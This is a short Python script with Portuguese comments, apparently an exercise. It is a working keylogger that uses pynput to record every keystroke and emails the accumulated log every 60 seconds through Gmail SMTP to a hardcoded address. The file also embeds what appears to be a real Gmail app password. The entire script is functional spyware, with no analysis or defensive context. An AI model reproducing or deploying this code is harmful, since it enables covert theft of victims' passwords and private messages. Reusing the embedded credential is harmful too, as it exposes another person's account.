from pynput import keyboard
import smtplib 
from email.mime.text import MIMEText 
from threading import Timer

log = ""

#CONFIGURAÇÕES DO EMAIL
EMAIL_ORIGEM = "kaua.dio.teste@gmail.com"
EMAIL_DESTINO = "kaua.dio.teste@gmail.com"
SENHA_EMAIL = "nlkg nkgt xltk aths"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Keylogger Log'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            log = ""
        except Exception as e:
            print(f"Error sending email: {e}")

    # Agendar o envio do email a cada 60 segundos
    Timer(60, enviar_email).start()
def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += " "
        else:
            pass  # Ignora outras teclas de controle    
        
#Inicia o Keylogger
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Inicia o envio de email
    listener.join()